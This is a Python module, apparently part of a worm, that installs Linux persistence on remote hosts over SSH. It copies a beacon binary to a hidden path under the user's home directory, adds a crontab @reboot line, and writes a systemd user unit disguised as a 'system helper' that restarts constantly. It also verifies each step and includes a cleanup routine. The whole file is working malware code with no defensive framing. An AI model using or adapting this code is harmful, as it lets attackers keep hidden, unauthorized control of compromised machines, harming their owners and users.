# modules/persist.py — phase 4, linux persistence
# crontab @reboot + systemd user unit. Stable path under $HOME.
import os
import subprocess
import shutil
from pathlib import Path

BEACON_STABLE = "~/.local/bin/.b"
UNIT_NAME = "worm.service"
CRON_LINE = "@reboot $HOME/.local/bin/.b >/dev/null 2>&1"


def _run_remote(ssh_call, command, timeout=20):
    """ssh_call is the lambda (ip, user, pw, cmd) -> result."""
    return ssh_call(command, timeout=timeout)


def install(ip, user, pw, ssh_call):
    """Install persistence on a remote host.
    ssh_call(cmd, timeout=) -> subprocess.CompletedProcess-like with .returncode/.stdout/.stderr.
    """
    steps = [
        # 1. stable path
        (f"mkdir -p ~/.local/bin && cp /tmp/.w {BEACON_STABLE} && chmod +x {BEACON_STABLE}", "copy beacon"),

        # 2. crontab @reboot (idempotent — grep before add)
        (
            "crontab -l 2>/dev/null | grep -v '.local/bin/.b' | "
            f"(cat; echo '{CRON_LINE}') | crontab -",
            "install cron",
        ),

        # 3. systemd user unit
        (
            "mkdir -p ~/.config/systemd/user && "
            "cat > ~/.config/systemd/user/" + UNIT_NAME + " <<'EOF'\n"
            "[Unit]\n"
            "Description=system helper\n"
            "After=network.target\n"
            "\n"
            "[Service]\n"
            "ExecStart=%h/.local/bin/.b\n"
            "Restart=always\n"
            "RestartSec=30\n"
            "\n"
            "[Install]\n"
            "WantedBy=default.target\n"
            "EOF",
            "write systemd unit",
        ),

        # 4. enable + start (systemctl --user works without a TTY? yes with XDG_RUNTIME_DIR)
        (
            "XDG_RUNTIME_DIR=/run/user/$(id -u) systemctl --user daemon-reload; "
            "XDG_RUNTIME_DIR=/run/user/$(id -u) systemctl --user enable " + UNIT_NAME + " 2>&1; "
            "XDG_RUNTIME_DIR=/run/user/$(id -u) systemctl --user start " + UNIT_NAME + " 2>&1 || true",
            "enable systemd",
        ),

        # 5. verify
        ("ls -la " + BEACON_STABLE, "verify path"),
        ("crontab -l 2>/dev/null | grep .local/bin/.b", "verify cron"),
        (
            "XDG_RUNTIME_DIR=/run/user/$(id -u) systemctl --user is-enabled " + UNIT_NAME + " 2>/dev/null || echo 'not-enabled'",
            "verify systemd",
        ),
    ]

    ok = 0
    for cmd, label in steps:
        r = ssh_call(cmd, timeout=25)
        rc = r.returncode if hasattr(r, "returncode") else 0
        out = (r.stdout or "").strip() if hasattr(r, "stdout") else ""
        err = (r.stderr or "").strip() if hasattr(r, "stderr") else ""

        if rc != 0:
            print(f"[persist] {ip} FAIL {label}: rc={rc} err={err[:120]}")
        else:
            print(f"[persist] {ip} OK {label}" + (f" — {out[:80]}" if out else ""))
            ok += 1

    return ok == len(steps)


def uninstall(ip, user, pw, ssh_call):
    """Remove persistence artifacts."""
    ssh_call("crontab -l 2>/dev/null | grep -v '.local/bin/.b' | crontab -", timeout=15)
    ssh_call(f"rm -f ~/.config/systemd/user/{UNIT_NAME} ~/.local/bin/.b", timeout=15)
    ssh_call(
        f"XDG_RUNTIME_DIR=/run/user/$(id -u) systemctl --user disable {UNIT_NAME} 2>/dev/null; true",
        timeout=15,
    )
    print(f"[persist] {ip} cleaned")